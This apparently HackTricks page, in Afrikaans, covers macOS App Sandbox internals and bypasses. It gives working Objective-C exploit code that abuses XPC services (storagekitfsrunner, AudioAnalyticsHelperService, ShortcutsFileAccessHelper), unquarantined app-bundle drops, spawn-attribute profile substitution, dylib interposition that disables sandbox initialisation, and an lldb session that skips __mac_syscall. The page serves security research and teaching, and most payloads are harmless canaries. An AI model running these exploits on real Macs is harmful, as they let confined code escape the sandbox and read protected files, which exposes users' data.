# macOS Sandbox Debug & Bypass

{{#include ../../../../../banners/hacktricks-training.md}}

## Sandbox-laaiproses

<figure><img src="../../../../../images/image (901).png" alt=""><figcaption><p>Beeld van <a href="http://newosxbook.com/files/HITSB.pdf">http://newosxbook.com/files/HITSB.pdf</a></p></figcaption></figure>

In die vorige beeld kan jy sien **hoe die sandbox gelaai word** wanneer ’n toepassing met die entitlement **`com.apple.security.app-sandbox`** uitgevoer word.

Die compiler sal `/usr/lib/libSystem.B.dylib` aan die binary koppel.

Dan roep **`libSystem.B`** verskeie funksies totdat **`xpc_pipe_routine`** die toepassing se entitlements aan **`securityd`** stuur. Securityd kontroleer of die proses binne die sandbox in kwarantyn geplaas moet word en, indien wel, plaas dit daar.\
Laastens word die sandbox geaktiveer met ’n oproep na **`__sandbox_ms`**, wat **`__mac_syscall`** oproep.<sup>[[1]](#references)[[3]](#references)</sup>

## Moontlike bypasses

### Omseiling van die quarantine-kenmerk

**Lêers wat deur sandboxed prosesse geskep word**, kry die **quarantine-kenmerk** bygevoeg om sandbox escapes te voorkom: as jy ’n nuwe toepassing neersit en dit probeer begin, keer die quarantine-vlag dit. Daarom, **as jy ’n lêer of vouer *sonder* die quarantine-kenmerk kan neersit, kan jy uit die App Sandbox ontsnap** — neersit eenvoudig ’n `.app`-bundel en begin dit met `open`, aangesien die nuut geloodsde proses onder LaunchServices en nie binne jou sandbox loop nie.

Die betroubare manier om ’n **neergesette lêer sonder quarantine** te kry, is om **’n ander proses te vra om die lêer vir jou te skep**. Soos gedokumenteer in [**A New Era of macOS Sandbox Escapes**](https://jhftss.github.io/A-New-Era-of-macOS-Sandbox-Escapes/) deur Mickey Jin, merk die **App Sandbox** neergesette lêers met quarantine, maar **XPC-dienste wat onder die Service Sandbox loop, doen dit nie**. Verskeie ongeverifieerde XPC-dienste kon dus as ’n primitief vir “quarantine laundering” gebruik word:<sup>[[4]](#references)</sup>

- **CVE-2023-27944** (`TrialArchivingService`) en **CVE-2023-32414** (`ArchiveService`): onttrek ’n argief wat deur ’n sandboxed toepassing verskaf is na ’n gekose ligging **sonder om die quarantine xattr na die onttrekte inhoud oor te dra**.
- **CVE-2023-42977** (`PerfPowerServicesSignpostReader`): path traversal in `submitSignpostDataWithConfig:` het toegelaat dat **willekeurige gidse sonder quarantine geskep word**, wat genoeg is om ’n volledige `.app`-bundelstruktuur buite die container op te bou.
- **CVE-2024-27864** (`diskimagescontroller.xpc`): heg ’n DMG met quarantine aan **sonder om die gevolglike toestel in kwarantyn te plaas**, sodat die toepassings op die gemonteerde volume begin kan word.

> [!TIP]
> Onttrekking **verwyder gewoonlik die uitvoerbare toestemmingsbis**. Die oplossing wat in CVE-2023-27944 gebruik is, was om ’n **symlink** na ’n bestaande ondertekende stelselbinary (bv. `/System/Library/CoreServices/Automator Application Stub`) as die bundel se hoofuitvoerbare lêer te plaas. Dit bly dan uitvoerbaar sonder dat die neergesette lêer `+x` nodig het.

> [!CAUTION]
> Dit werk omdat die kontrole deur die **vlag op die item wat begin word** bepaal word: *"When an app or other executable code is run from the Finder or GUI, macOS checks its quarantine flag before loading it"*, en eers daarna *"it's handed over to Gatekeeper for full 'first run' security checks"* ([Explainer: Quarantine](https://eclecticlight.co/2021/12/11/explainer-quarantine/)). Geen vlag op die bundel wat jy begin nie, beteken geen Gatekeeper-kontrole nie — presies die primitief wat die bogenoemde CVE’s bied.<sup>[[5]](#references)</sup>
>
> Let daarop dat as ’n `.app`-bundel reeds gemagtig is om te loop (dit het ’n quarantine xattr met die vlag "authorized to run" daarop), jy dit ook kan misbruik... behalwe dat jy nou nie binne **`.app`**-bundels kan skryf nie, tensy jy sekere bevoorregte TCC-perms het (wat jy nie binne ’n sandbox sal hê nie).

### Misbruik van Open-funksionaliteit

In die [**laaste voorbeelde van Word sandbox-bypass**](macos-office-sandbox-bypasses.md#word-sandbox-bypass-via-login-items-and-.zshenv) kan jy sien hoe die **`open`**-cli-funksionaliteit misbruik kan word om die sandbox te omseil.


{{#ref}}
macos-office-sandbox-bypasses.md
{{#endref}}

### Launch Agents/Daemons

Selfs al is ’n toepassing **bedoel om sandboxed te wees** (`com.apple.security.app-sandbox`), is dit moontlik om die sandbox te omseil as dit byvoorbeeld **vanuit ’n LaunchAgent** (`~/Library/LaunchAgents`) uitgevoer word.\
Soos verduidelik in [**hierdie plasing**](https://www.vicarius.io/vsociety/posts/cve-2023-26818-sandbox-macos-tcc-bypass-w-telegram-using-dylib-injection-part-2-3?q=CVE-2023-26818), kan jy, as jy volharding met ’n sandboxed toepassing wil verkry, dit outomaties as ’n LaunchAgent laat uitvoer en moontlik kwaadwillige kode via DyLib-omgewingsveranderlikes inspuit.<sup>[[6]](#references)</sup>

### Misbruik van outostart-liggings

As ’n sandboxed proses **kan skryf** na ’n plek waar **’n toepassing sonder sandbox later die binary sal uitvoer**, sal dit **kan ontsnap deur bloot** die binary daar te plaas. `~/Library/LaunchAgents` of `/System/Library/LaunchDaemons` is goeie voorbeelde van sulke liggings.

Hiervoor het jy dalk selfs **2 stappe** nodig: Laat ’n proses met ’n **meer permissiewe sandbox** (`file-read*`, `file-write*`) jou kode uitvoer, wat dan werklik sal skryf na ’n plek waar dit **sonder sandbox uitgevoer sal word**.

Kyk na hierdie bladsy oor **outostart-liggings**:


{{#ref}}
../../../../macos-auto-start-locations.md
{{#endref}}

### Misbruik van ander prosesse

As jy vanuit die sandboxed proses **ander prosesse kan kompromitteer** wat in minder beperkende sandboxes (of geen sandbox) loop, sal jy uit hul sandboxes kan ontsnap:


{{#ref}}
../../../macos-proces-abuse/
{{#endref}}

### Beskikbare stelsel- en gebruiker-Mach-dienste

Die sandbox laat ook kommunikasie met sekere **Mach-dienste** toe via XPC, soos gedefinieer in die profiel `application.sb`. As jy een van hierdie dienste kan **misbruik**, kan jy dalk **uit die sandbox ontsnap**.

Soos aangedui in [hierdie writeup](https://jhftss.github.io/A-New-Era-of-macOS-Sandbox-Escapes/), word die inligting oor Mach-dienste in `/System/Library/xpc/launchd.plist` gestoor. Jy kan al die stelsel- en gebruiker-Mach-dienste vind deur in daardie lêer vir `<string>System</string>` en `<string>User</string>` te soek.<sup>[[4]](#references)</sup>

Verder kan jy kontroleer of ’n Mach-diens vir ’n sandboxed toepassing beskikbaar is deur `bootstrap_look_up` aan te roep:

```objectivec
void checkService(const char *serviceName) {
    mach_port_t service_port = MACH_PORT_NULL;
    kern_return_t err = bootstrap_look_up(bootstrap_port, serviceName, &service_port);
    if (!err) {
      NSLog(@"available service:%s", serviceName);
      mach_port_deallocate(mach_task_self_, service_port);
    }
}

void print_available_xpc(void) {
    NSDictionary<NSString*, id>* dict = [NSDictionary dictionaryWithContentsOfFile:@"/System/Library/xpc/launchd.plist"];
    NSDictionary<NSString*, id>* launchDaemons = dict[@"LaunchDaemons"];
    for (NSString* key in launchDaemons) {
      NSDictionary<NSString*, id>* job = launchDaemons[key];
      NSDictionary<NSString*, id>* machServices = job[@"MachServices"];
      for (NSString* serviceName in machServices) {
          checkService(serviceName.UTF8String);
      }
    }
}
```

### Beskikbare PID Mach services

Hierdie Mach services is aanvanklik misbruik om [uit die sandbox te ontsnap in hierdie skryfstuk](https://jhftss.github.io/A-New-Era-of-macOS-Sandbox-Escapes/). Destyds was **al die XPC services wat deur 'n toepassing en sy framework vereis word** sigbaar in die toepassing se PID-domein (dit is Mach Services met `ServiceType` as `Application`).<sup>[[4]](#references)</sup>

Om **'n PID Domain XPC service te kontak**, hoef jy dit net binne die toepassing te registreer met 'n reël soos:

```objectivec
[[NSBundle bundleWithPath:@“/System/Library/PrivateFrameworks/ShoveService.framework"]load];
```

Verder is dit moontlik om al die **Application** Mach-dienste te vind deur in `System/Library/xpc/launchd.plist` na `<string>Application</string>` te soek.

Nog ’n manier om geldige xpc-dienste te vind, is om dié in die volgende plekke na te gaan:

```bash
find /System/Library/Frameworks -name "*.xpc"
find /System/Library/PrivateFrameworks -name "*.xpc"
```

Verskeie voorbeelde wat hierdie tegniek misbruik, kan in die [**oorspronklike uiteensetting**](https://jhftss.github.io/A-New-Era-of-macOS-Sandbox-Escapes/) gevind word. Die volgende is egter ’n paar opgesomde voorbeelde.<sup>[[4]](#references)</sup>

#### /System/Library/PrivateFrameworks/StorageKit.framework/XPCServices/storagekitfsrunner.xpc

Hierdie diens laat elke XPC-verbinding toe deur altyd `YES` terug te gee, en die metode `runTask:arguments:withReply:` voer ’n arbitrêre opdrag met arbitrêre parameters uit.

Die exploit was “so eenvoudig soos”:

```objectivec
@protocol SKRemoteTaskRunnerProtocol
-(void)runTask:(NSURL *)task arguments:(NSArray *)args withReply:(void (^)(NSNumber *, NSError *))reply;
@end

void exploit_storagekitfsrunner(void) {
    [[NSBundle bundleWithPath:@"/System/Library/PrivateFrameworks/StorageKit.framework"] load];
    NSXPCConnection * conn = [[NSXPCConnection alloc] initWithServiceName:@"com.apple.storagekitfsrunner"];
    conn.remoteObjectInterface = [NSXPCInterface interfaceWithProtocol:@protocol(SKRemoteTaskRunnerProtocol)];
    [conn setInterruptionHandler:^{NSLog(@"connection interrupted!");}];
    [conn setInvalidationHandler:^{NSLog(@"connection invalidated!");}];
    [conn resume];
    
    [[conn remoteObjectProxy] runTask:[NSURL fileURLWithPath:@"/usr/bin/touch"] arguments:@[@"/tmp/sbx"] withReply:^(NSNumber *bSucc, NSError *error) {
        NSLog(@"run task result:%@, error:%@", bSucc, error);
    }];
}
```

#### /System/Library/PrivateFrameworks/AudioAnalyticsInternal.framework/XPCServices/AudioAnalyticsHelperService.xpc

Hierdie XPC-diens het elke kliënt toegelaat deur altyd `YES` terug te gee, en die `createZipAtPath:hourThreshold:withReply:`-metode het die pad na ’n vouer aanvaar en dit in ’n ZIP-lêer saamgepers.

Daarom is dit moontlik om ’n vals toepassingvouerstruktuur te genereer, dit saam te pers, dit dan te dekomprimeer en uit te voer om uit die sandbox te ontsnap, aangesien die nuwe lêers nie die quarantine-kenmerk sal hê nie.

Die exploit was:

```objectivec
@protocol AudioAnalyticsHelperServiceProtocol
-(void)pruneZips:(NSString *)path hourThreshold:(int)threshold withReply:(void (^)(id *))reply;
-(void)createZipAtPath:(NSString *)path hourThreshold:(int)threshold withReply:(void (^)(id *))reply;
@end
void exploit_AudioAnalyticsHelperService(void) {
    NSString *currentPath = NSTemporaryDirectory();
    chdir([currentPath UTF8String]);
    NSLog(@"======== preparing payload at the current path:%@", currentPath);
    system("mkdir -p compressed/poc.app/Contents/MacOS; touch 1.json");
    [@"#!/bin/bash\ntouch /tmp/sbx\n" writeToFile:@"compressed/poc.app/Contents/MacOS/poc" atomically:YES encoding:NSUTF8StringEncoding error:0];
    system("chmod +x compressed/poc.app/Contents/MacOS/poc");
    
    [[NSBundle bundleWithPath:@"/System/Library/PrivateFrameworks/AudioAnalyticsInternal.framework"] load];
    NSXPCConnection * conn = [[NSXPCConnection alloc] initWithServiceName:@"com.apple.internal.audioanalytics.helper"];
    conn.remoteObjectInterface = [NSXPCInterface interfaceWithProtocol:@protocol(AudioAnalyticsHelperServiceProtocol)];
    [conn resume];
    
    [[conn remoteObjectProxy] createZipAtPath:currentPath hourThreshold:0 withReply:^(id *error){
        NSDirectoryEnumerator *dirEnum = [[[NSFileManager alloc] init] enumeratorAtPath:currentPath];
        NSString *file;
        while ((file = [dirEnum nextObject])) {
            if ([[file pathExtension] isEqualToString: @"zip"]) {
                // open the zip
                NSString *cmd = [@"open " stringByAppendingString:file];
                system([cmd UTF8String]);

                sleep(3); // wait for decompression and then open the payload (poc.app)
                NSString *cmd2 = [NSString stringWithFormat:@"open /Users/%@/Downloads/%@/poc.app", NSUserName(), [file stringByDeletingPathExtension]];
                system([cmd2 UTF8String]);
                break;
            }
        }
    }];
}
```

#### /System/Library/PrivateFrameworks/WorkflowKit.framework/XPCServices/ShortcutsFileAccessHelper.xpc

Hierdie XPC-diens laat toe dat lees- en skryftoegang tot ’n arbitrêre URL via die metode `extendAccessToURL:completion:` aan die XPC-kliënt verleen word. Die metode het enige verbinding aanvaar. Omdat die XPC-diens FDA het, is dit moontlik om hierdie toestemmings te misbruik om TCC heeltemal te omseil.

Die exploit was:

```objectivec
@protocol WFFileAccessHelperProtocol
- (void) extendAccessToURL:(NSURL *) url completion:(void (^) (FPSandboxingURLWrapper *, NSError *))arg2;
@end
typedef int (*PFN)(const char *);
void expoit_ShortcutsFileAccessHelper(NSString *target) {
    [[NSBundle bundleWithPath:@"/System/Library/PrivateFrameworks/WorkflowKit.framework"]load];
    NSXPCConnection * conn = [[NSXPCConnection alloc] initWithServiceName:@"com.apple.WorkflowKit.ShortcutsFileAccessHelper"];
    conn.remoteObjectInterface = [NSXPCInterface interfaceWithProtocol:@protocol(WFFileAccessHelperProtocol)];
    [conn.remoteObjectInterface setClasses:[NSSet setWithArray:@[[NSError class], objc_getClass("FPSandboxingURLWrapper")]] forSelector:@selector(extendAccessToURL:completion:) argumentIndex:0 ofReply:1];
    [conn resume];
    
    [[conn remoteObjectProxy] extendAccessToURL:[NSURL fileURLWithPath:target] completion:^(FPSandboxingURLWrapper *fpWrapper, NSError *error) {
        NSString *sbxToken = [[NSString alloc] initWithData:[fpWrapper scope] encoding:NSUTF8StringEncoding];
        NSURL *targetURL = [fpWrapper url];
        
        void *h = dlopen("/usr/lib/system/libsystem_sandbox.dylib", 2);
        PFN sandbox_extension_consume = (PFN)dlsym(h, "sandbox_extension_consume");
        if (sandbox_extension_consume([sbxToken UTF8String]) == -1)
            NSLog(@"Fail to consume the sandbox token:%@", sbxToken);
        else {
            NSLog(@"Got the file R&W permission with sandbox token:%@", sbxToken);
            NSLog(@"Read the target content:%@", [NSData dataWithContentsOfURL:targetURL]);
        }
    }];
}
```

### Statiese kompileer en dinamies skakel

[**This research**](https://saagarjha.com/blog/2020/05/20/mac-app-store-sandbox-escape/) het 2 maniere ontdek om die Sandbox te omseil. Dit is omdat die sandbox vanuit userland toegepas word wanneer die **libSystem**-library gelaai word. As ’n binary kon keer dat dit gelaai word, sou die binary nooit in die sandbox geplaas word nie:<sup>[[2]](#references)</sup>

- As die binary **heeltemal staties gekompileer** was, kon dit keer dat daardie library gelaai word.
- As die **binary geen libraries hoef te laai nie** (omdat die linker ook in libSystem is), hoef dit nie libSystem te laai nie.

### Shellcodes

Let daarop dat **selfs shellcodes** in ARM64 met `libSystem.dylib` geskakel moet word:

```bash
ld -o shell shell.o -macosx_version_min 13.0
ld: dynamic executables or dylibs must link with libSystem.dylib for architecture arm64
```

### Beperkings wat nie geërf word nie

Soos verduidelik in die **[bonus van hierdie skrywe](https://jhftss.github.io/A-New-Era-of-macOS-Sandbox-Escapes/)**, 'n sandbox-beperking soos:<sup>[[4]](#references)</sup>

```
(version 1)
(allow default)
(deny file-write* (literal "/private/tmp/sbx"))
```

kan omseil word deur ’n nuwe proses wat byvoorbeeld die volgende uitvoer:

```bash
mkdir -p /tmp/poc.app/Contents/MacOS
echo '#!/bin/sh\n touch /tmp/sbx' > /tmp/poc.app/Contents/MacOS/poc
chmod +x /tmp/poc.app/Contents/MacOS/poc
open /tmp/poc.app
```

Maar hierdie nuwe proses sal natuurlik nie entitlements of voorregte van die ouerproses erf nie.

### Vervanging van ’n geërfde sandbox met spawn-attribuutte (ouer macOS)

’n Gewone `posix_spawn()`-kindproses erf sy ouer se sandbox. In macOS-bouweergawes voor die regstelling van Februarie 2026 kon ’n sandboxed ouer eerder ’n **ingeboude profielnaam** aan die `Sandbox` MAC-beleid deurgee via `posix_spawnattr_setmacpolicyinfo_np()`. Die kindproses het dan daardie profiel ontvang *in plaas van* die ouer se beperkings. Die ingeboude `no-network`-profiel het steeds toegang tot die gebruiker se tuisgids toegelaat, dus kon ’n kindproses soos `/bin/bash` op lêers werk waartoe die App Sandbox-ouer nie toegang gehad het nie. Dit verskil van die [LaunchServices `open`-roete](#not-inherited-restrictions), waar ’n aparte diens die proses begin. Sien [MACF-beleidspesifieke spawn-attribuutte](../../macos-macf-mandatory-access-control-framework.md#policy-specific-spawn-attributes-as-a-macf-input) vir die algemene invoerroete.<sup>[[7]](#references)</sup>

Om die grens op ’n **geraakte, geïsoleerde macOS-gasheer** te toets, skep ’n onskadelike canary in die tuisgids, buite die app-houer. Begin dieselfde kindproses eers vanaf ’n reeds-sandboxed ouer met gewone `posix_spawn()` en dan met ’n Sandbox spawn-attribuutblob wat `no-network` kies; vergelyk of die kindproses die canary kan lees. Die volgende fragment gebruik die private `sandbox_spawnattr_t`-definisie en funksieverklarings in Siguza se [voorbeeld-launcher](https://gist.github.com/Siguza/e9e6e2387b11ee5aec1b1c27c60d43ec). Voeg gewone foutafhandeling by wanneer jy dit in ’n toetstoepassing integreer.<sup>[[7]](#references)[[8]](#references)</sup>

```c
sandbox_spawnattr_t sb;
posix_spawnattr_t attr;
pid_t pid;
char *argv[] = {"/bin/bash", "-c", "cat \"$HOME/sandbox-canary.txt\"", NULL};
sandbox_spawnattrs_init(&sb);
sandbox_spawnattrs_setprofilename(&sb, "no-network");
posix_spawnattr_init(&attr);
posix_spawnattr_setmacpolicyinfo_np(&attr, "Sandbox", &sb, sizeof(sb));
int err = posix_spawn(&pid, "/bin/bash", NULL, &attr, argv, environ);
if (!err) waitpid(pid, NULL, 0);
```

’n Suksesvolle `posix_spawn()`-terugkeer bewys nie dat die sandbox ontsnap is nie: kontroleer die **kindproses se effektiewe lêertoegang** teenoor die basislyn vir ’n gewone kindproses. Gepatchte stelsels verwerp ’n ingeboude profiel wat deur ’n oproeper aangevra word wat reeds in ’n sandbox is, tensy die oproeper die private `com.apple.private.security.sandbox-spawnattrs`-entitlement het. Moenie hierdie historiese gedrag as ’n huidige omseiling beskou nie.<sup>[[7]](#references)</sup>

### Entitlements

Let daarop dat selfs al kan sekere **aksies** deur die sandbox **toegelaat word** as ’n toepassing ’n spesifieke **entitlement** het, soos in:

```scheme
(when (entitlement "com.apple.security.network.client")
      (allow network-outbound (remote ip))
      (allow mach-lookup
             (global-name "com.apple.airportd")
             (global-name "com.apple.cfnetwork.AuthBrokerAgent")
             (global-name "com.apple.cfnetwork.cfnetworkagent")
             [...]
```

### Interposting Bypass

Vir meer inligting oor **Interposting**, kyk na:


{{#ref}}
../../../macos-proces-abuse/macos-function-hooking.md
{{#endref}}

#### Interpost `_libsecinit_initializer` om sandboxing te voorkom

```c
// gcc -dynamiclib interpose.c -o interpose.dylib

#include <stdio.h>

void _libsecinit_initializer(void);

void overriden__libsecinit_initializer(void) {
    printf("_libsecinit_initializer called\n");
}

__attribute__((used, section("__DATA,__interpose"))) static struct {
	void (*overriden__libsecinit_initializer)(void);
	void (*_libsecinit_initializer)(void);
}
_libsecinit_initializer_interpose = {overriden__libsecinit_initializer, _libsecinit_initializer};
```

```bash
DYLD_INSERT_LIBRARIES=./interpose.dylib ./sand
_libsecinit_initializer called
Sandbox Bypassed!
```

#### Interpost `__mac_syscall` om die Sandbox te voorkom

```c:interpose.c
// gcc -dynamiclib interpose.c -o interpose.dylib

#include <stdio.h>
#include <string.h>

// Forward Declaration
int __mac_syscall(const char *_policyname, int _call, void *_arg);

// Replacement function
int my_mac_syscall(const char *_policyname, int _call, void *_arg) {
    printf("__mac_syscall invoked. Policy: %s, Call: %d\n", _policyname, _call);
    if (strcmp(_policyname, "Sandbox") == 0 && _call == 0) {
        printf("Bypassing Sandbox initiation.\n");
        return 0; // pretend we did the job without actually calling __mac_syscall
    }
    // Call the original function for other cases
    return __mac_syscall(_policyname, _call, _arg);
}

// Interpose Definition
struct interpose_sym {
    const void *replacement;
    const void *original;
};

// Interpose __mac_syscall with my_mac_syscall
__attribute__((used)) static const struct interpose_sym interposers[] __attribute__((section("__DATA, __interpose"))) = {
    { (const void *)my_mac_syscall, (const void *)__mac_syscall },
};
```

```bash
DYLD_INSERT_LIBRARIES=./interpose.dylib ./sand

__mac_syscall invoked. Policy: Sandbox, Call: 2
__mac_syscall invoked. Policy: Sandbox, Call: 2
__mac_syscall invoked. Policy: Sandbox, Call: 0
Bypassing Sandbox initiation.
__mac_syscall invoked. Policy: Quarantine, Call: 87
__mac_syscall invoked. Policy: Sandbox, Call: 4
Sandbox Bypassed!
```

### Debug & bypass Sandbox met lldb

Kom ons compileer 'n toepassing wat in 'n sandbox behoort te wees:

{{#tabs}}
{{#tab name="sand.c"}}

```c
#include <stdlib.h>
int main() {
    system("cat ~/Desktop/del.txt");
}
```

{{#endtab}}

{{#tab name="entitlements.xml"}}

```xml
<!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN" "http://www.apple.com/DTDs/PropertyList-1.0.dtd"> <plist version="1.0">
<dict>
<key>com.apple.security.app-sandbox</key>
<true/>
</dict>
</plist>
```

{{#endtab}}

{{#tab name="Info.plist"}}

```xml
<plist version="1.0">
<dict>
    <key>CFBundleIdentifier</key>
    <string>xyz.hacktricks.sandbox</string>
    <key>CFBundleName</key>
    <string>Sandbox</string>
</dict>
</plist>
```

{{#endtab}}
{{#endtabs}}

Kompileer dan die app:

```bash
# Compile it
gcc -Xlinker -sectcreate -Xlinker __TEXT -Xlinker __info_plist -Xlinker Info.plist sand.c -o sand

# Create a certificate for "Code Signing"

# Apply the entitlements via signing
codesign -s <cert-name> --entitlements entitlements.xml sand
```

> [!CAUTION]
> Die app sal probeer om die lêer **`~/Desktop/del.txt`** te **lees**, wat die **Sandbox nie sal toelaat nie**.\
> Skep ’n lêer daarin, want sodra die Sandbox omseil is, sal die app dit kan lees:
>
> ```bash
> echo "Sandbox Bypassed" > ~/Desktop/del.txt
> ```

Kom ons debug die toepassing om te sien wanneer die Sandbox gelaai word:

```bash
# Load app in debugging
lldb ./sand

# Set breakpoint in xpc_pipe_routine
(lldb) b xpc_pipe_routine

# run
(lldb) r

# This breakpoint is reached by different functionalities
# Check in the backtrace is it was de sandbox one the one that reached it
# We are looking for the one libsecinit from libSystem.B, like the following one:
(lldb) bt
* thread #1, queue = 'com.apple.main-thread', stop reason = breakpoint 1.1
  * frame #0: 0x00000001873d4178 libxpc.dylib`xpc_pipe_routine
    frame #1: 0x000000019300cf80 libsystem_secinit.dylib`_libsecinit_appsandbox + 584
    frame #2: 0x00000001874199c4 libsystem_trace.dylib`_os_activity_initiate_impl + 64
    frame #3: 0x000000019300cce4 libsystem_secinit.dylib`_libsecinit_initializer + 80
    frame #4: 0x0000000193023694 libSystem.B.dylib`libSystem_initializer + 272

# To avoid lldb cutting info
(lldb) settings set target.max-string-summary-length 10000

# The message is in the 2 arg of the xpc_pipe_routine function, get it with:
(lldb) p (char *) xpc_copy_description($x1)
(char *) $0 = 0x000000010100a400 "<dictionary: 0x6000026001e0> { count = 5, transaction: 0, voucher = 0x0, contents =\n\t\"SECINITD_REGISTRATION_MESSAGE_SHORT_NAME_KEY\" => <string: 0x600000c00d80> { length = 4, contents = \"sand\" }\n\t\"SECINITD_REGISTRATION_MESSAGE_IMAGE_PATHS_ARRAY_KEY\" => <array: 0x600000c00120> { count = 42, capacity = 64, contents =\n\t\t0: <string: 0x600000c000c0> { length = 14, contents = \"/tmp/lala/sand\" }\n\t\t1: <string: 0x600000c001e0> { length = 22, contents = \"/private/tmp/lala/sand\" }\n\t\t2: <string: 0x600000c000f0> { length = 26, contents = \"/usr/lib/libSystem.B.dylib\" }\n\t\t3: <string: 0x600000c00180> { length = 30, contents = \"/usr/lib/system/libcache.dylib\" }\n\t\t4: <string: 0x600000c00060> { length = 37, contents = \"/usr/lib/system/libcommonCrypto.dylib\" }\n\t\t5: <string: 0x600000c001b0> { length = 36, contents = \"/usr/lib/system/libcompiler_rt.dylib\" }\n\t\t6: <string: 0x600000c00330> { length = 33, contents = \"/usr/lib/system/libcopyfile.dylib\" }\n\t\t7: <string: 0x600000c00210> { length = 35, contents = \"/usr/lib/system/libcorecry"...

# The 3 arg is the address were the XPC response will be stored
(lldb) register read x2
  x2 = 0x000000016fdfd660

# Move until the end of the function
(lldb) finish

# Read the response
## Check the address of the sandbox container in SECINITD_REPLY_MESSAGE_CONTAINER_ROOT_PATH_KEY
(lldb) memory read -f p 0x000000016fdfd660 -c 1
0x16fdfd660: 0x0000600003d04000
(lldb) p (char *) xpc_copy_description(0x0000600003d04000)
(char *) $4 = 0x0000000100204280 "<dictionary: 0x600003d04000> { count = 7, transaction: 0, voucher = 0x0, contents =\n\t\"SECINITD_REPLY_MESSAGE_CONTAINER_ID_KEY\" => <string: 0x600000c04d50> { length = 22, contents = \"xyz.hacktricks.sandbox\" }\n\t\"SECINITD_REPLY_MESSAGE_QTN_PROC_FLAGS_KEY\" => <uint64: 0xaabe660cef067137>: 2\n\t\"SECINITD_REPLY_MESSAGE_CONTAINER_ROOT_PATH_KEY\" => <string: 0x600000c04e10> { length = 65, contents = \"/Users/carlospolop/Library/Containers/xyz.hacktricks.sandbox/Data\" }\n\t\"SECINITD_REPLY_MESSAGE_SANDBOX_PROFILE_DATA_KEY\" => <data: 0x600001704100>: { length = 19027 bytes, contents = 0x0000f000ba0100000000070000001e00350167034d03c203... }\n\t\"SECINITD_REPLY_MESSAGE_VERSION_NUMBER_KEY\" => <int64: 0xaa3e660cef06712f>: 1\n\t\"SECINITD_MESSAGE_TYPE_KEY\" => <uint64: 0xaabe660cef067137>: 2\n\t\"SECINITD_REPLY_FAILURE_CODE\" => <uint64: 0xaabe660cef067127>: 0\n}"

# To bypass the sandbox we need to skip the call to __mac_syscall
# Lets put a breakpoint in __mac_syscall when x1 is 0 (this is the code to enable the sandbox)
(lldb) breakpoint set --name __mac_syscall --condition '($x1 == 0)'
(lldb) c

# The 1 arg is the name of the policy, in this case "Sandbox"
(lldb) memory read -f s $x0
0x19300eb22: "Sandbox"

#
# BYPASS
#

# Due to the previous bp, the process will be stopped in:
Process 2517 stopped
* thread #1, queue = 'com.apple.main-thread', stop reason = breakpoint 1.1
    frame #0: 0x0000000187659900 libsystem_kernel.dylib`__mac_syscall
libsystem_kernel.dylib`:
->  0x187659900 <+0>:  mov    x16, #0x17d
    0x187659904 <+4>:  svc    #0x80
    0x187659908 <+8>:  b.lo   0x187659928               ; <+40>
    0x18765990c <+12>: pacibsp

# To bypass jump to the b.lo address modifying some registers first
(lldb) breakpoint delete 1 # Remove bp
(lldb) register write $pc 0x187659928 #b.lo address
(lldb) register write $x0 0x00
(lldb) register write $x1 0x00
(lldb) register write $x16 0x17d
(lldb) c
Process 2517 resuming
Sandbox Bypassed!
Process 2517 exited with status = 0 (0x00000000)
```

> [!WARNING] > **Selfs wanneer die Sandbox omseil is, sal TCC die gebruiker vra of hy die proses wil toelaat om lêers vanaf die lessenaar te lees**

## <span class="translation-source-anchor" id="references"></span>Verwysings

- [1] [Jonathan Levin - Die Apple Sandbox: Dieper in die moeras (HITB GSEC 2016-skyfies)](http://newosxbook.com/files/HITSB.pdf)
- [2] [Saagar Jha - Ontsnapping uit die Mac App Store Sandbox](https://saagarjha.com/blog/2020/05/20/mac-app-store-sandbox-escape/)
- [3] [Jonathan Levin - Die Apple Sandbox: Dieper in die moeras (HITB GSEC 2016)](https://www.youtube.com/watch?v=mG715HcDgO8)
- [4] [Mickey Jin - ’n Nuwe era van macOS Sandbox-ontsnappings](https://jhftss.github.io/A-New-Era-of-macOS-Sandbox-Escapes/) (unquarantined drops via XPC services: CVE-2023-27944, CVE-2023-32414, CVE-2023-42977, CVE-2024-27864)
- [5] [The Eclectic Light Company - Verduideliking: Quarantine](https://eclecticlight.co/2021/12/11/explainer-quarantine/)
- [6] [Vicarius vSociety - CVE-2023-26818 (Sandbox): macOS TCC-omseiling met Telegram deur DyLib Injection (Deel 2)](https://www.vicarius.io/vsociety/posts/cve-2023-26818-sandbox-macos-tcc-bypass-w-telegram-using-dylib-injection-part-2-3?q=CVE-2023-26818)
- [7] [Om die Apple Sandbox te ontsnap deur ’n uitvoerbare lêer te begin](https://wts.dev/posts/sandbox-spawnattrs-escape/)
- [8] [Siguza - sandbox-exec, maar vir ingeboude profiele](https://gist.github.com/Siguza/e9e6e2387b11ee5aec1b1c27c60d43ec)

{{#include ../../../../../banners/hacktricks-training.md}}
